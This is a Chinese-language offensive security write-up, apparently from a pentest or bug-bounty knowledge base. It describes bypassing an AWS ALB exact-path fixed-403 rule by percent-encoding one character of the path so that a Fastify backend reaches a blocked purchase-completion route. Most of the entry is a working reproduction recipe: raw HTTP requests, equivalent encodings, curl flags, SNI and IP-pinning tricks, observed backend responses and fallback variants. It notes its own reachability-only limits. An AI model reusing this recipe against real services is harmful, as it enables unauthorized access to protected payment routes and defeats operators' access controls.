# AWS ALB 精确路径固定 403 规则 → 百分号编码绕过（Fastify 后端被封禁路由可达）

## 原理
- AWS ALB listener rule 对某精确路径配置了「固定响应 403」（本例 520B HTML，`server: awselb/2.0`），作为该路由的唯一遮挡层。
- ALB 规则按【未解码的原始路径】匹配；后端 Fastify（find-my-way）收到请求后先 URL 解码再路由。
- 于是对被封禁路径中任意一个字符做百分号编码（`c`→`%63`），ALB 规则不命中、请求透传后端，Fastify 正常路由到"已封禁"的 handler。
- 本质：边缘层与后端框架对"路径"的理解不一致（normalization mismatch）。同族可参考本库：Express 中间件 /API 大小写+编码绕过（auth-bypass）、gtoarcade 路径大小写绕过 geo 封锁（auth-bypass）、Breeze CF 内容规则 gzip body 绕过（waf）——同族不同层/不同变形。

## 适用面
- 边缘（ALB fixed-response 规则 / 同类 WAF path 精确黑名单）遮挡敏感路由 + 后端框架路由前自行解码：两条件同时满足即中招。
- 若 ALB 规则写成通配/正则、或边缘在匹配前先解码，则本招失效（见"失败时的常见原因"）。

## 前置条件
1. 可直连 <ALB_IP>:443（本例经 DoH 拿真实 IP 后 `--resolve` 直打）；TLS SNI 必须用 ALB 证书覆盖的域名（本例只认前端域名 SNI，直接用 API 域做 SNI 会被拒）。
2. Host 头指向 API vhost（ALB 按 Host 头路由到 Fastify 后端）。
3. 带业务必需头：本例 `Site-Domain: <PLAY_HOST>`；缺失时该路由返回 `500 {"message":"Malformed request","code":"PAYMENT_FAILED"}`（单次观察，Bearer 已轮换，待复核）。
4. 可选：任一合法低权 player Bearer（自有测试账号经登录接口换取），用于确认能进入中间件链。
5. curl 必须加 `--path-as-is`（防客户端规范化 `%xx`）与 `--noproxy '*'`（直连）。

## 复现
### ① 对照：确认 ALB 精确路径固定 403 存在（未编码）
```http
POST /player/purchase/test-processor/complete HTTP/1.1
Host: <API_HOST>
Site-Domain: <PLAY_HOST>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36
Content-Type: application/json

{}
```
判据：`HTTP/2 403` + `server: awselb/2.0` + `content-length: 520`（固定 HTML，与业务无关）。

### ② 绕过：路径任一字符百分号编码
```http
POST /player/purchase/test-processor/%63omplete HTTP/1.1
Host: <API_HOST>
Site-Domain: <PLAY_HOST>
User-Agent: ... Chrome/130.0.0.0 ...
Content-Type: application/json

{}
```
判据：不再是 awselb 403；无凭据时返回 Fastify `HTTP/1.1 401 {"message":"missing authorization header","code":"401","error":"missing authorization header"}` —— 已到后端。
等价编码（实测均命中，任一字符编码即可）：
`%74est-processor` / `comp%6cete` / `compl%65te` / `%70urchase` / `purchas%65`。

### ③ 带合法低权 Bearer：确认进入中间件链（副作用自检）
```http
POST /player/purchase/test-processor/%63omplete HTTP/1.1
Host: <API_HOST>
Site-Domain: <PLAY_HOST>
Authorization: Bearer <player_sessionToken>
Content-Type: application/json

{}
```
本例回显：`HTTP/1.1 401 {"message":"Challenge must be completed to continue","code":"challenge","challenge":{"type":"geolocation","provider":{"code":"xpoint","config":{"clientKey":"<xpoint_clientKey>"}}}}`
（178B，与既有购买端点 /player/purchase/intent 的围栏响应逐字节同款）。
副作用自检：调用前后各 `GET /player/balance`，本例 GOLD_COINS=20000 / WON_EMERALDS=0 前后一致 —— 只证可达，不制造业务写入。

### ④ 存在性旁证：GET 同一编码路径
`GET /player/purchase/test-processor/%63omplete` → `404 {"message":"Route GET:/player/purchase/test-processor/%63omplete not found",...}`
Fastify 风格 404 回显原始编码路径 ＝ 该路由仅注册了 POST。

## 判定标准
成立：同一请求唯一差异是路径编码；未编码 = 边缘固定 403，编码 = 后端应用响应（401/400/404/200 JSON）。
证伪条件（本条已实测排除）：
- 未编码路径也返回后端 401/400/404（而非 awselb 520B 403）→ 边缘根本没拦，题设不成立；
- 编码路径仍返回 awselb 403 → ALB 规则对解码后路径生效或用了通配/正则匹配，本招失效。

## 失败时的常见原因
- SNI 不对：ALB 只认证书覆盖域 → 用前端域名做 SNI（`--resolve` 到 ALB IP）+ Host 头指 API 域。
- 客户端二次规范化：curl 不加 `--path-as-is` 会改写 `%xx`。
- 缺业务头：后端在鉴权前校验 `Site-Domain`，缺失报 500 Malformed request。
- ALB 规则是通配/正则而非精确匹配：编码不改变匹配结果，换思路（大小写/双编码/分号等另测）。
- 绕过边缘 ≠ 绕过鉴权：被封路由通常仍在登录/风控之后。本例绕过层成功，但 handler 位于 player 鉴权 + Xpoint 地理围栏之后，业务影响（无真实支付完成购买/发放 SC）未在本轮闭环 —— 因此定级 medium（遮挡层失效 + 可达性证明），不要夸大为"可直接完成购买"。

## 合规边界
验证以"可达性"为界：不伪造围栏 challenge、不触发真实支付回调、不改写任何余额/订单；副作用自检（余额前后对照）必做。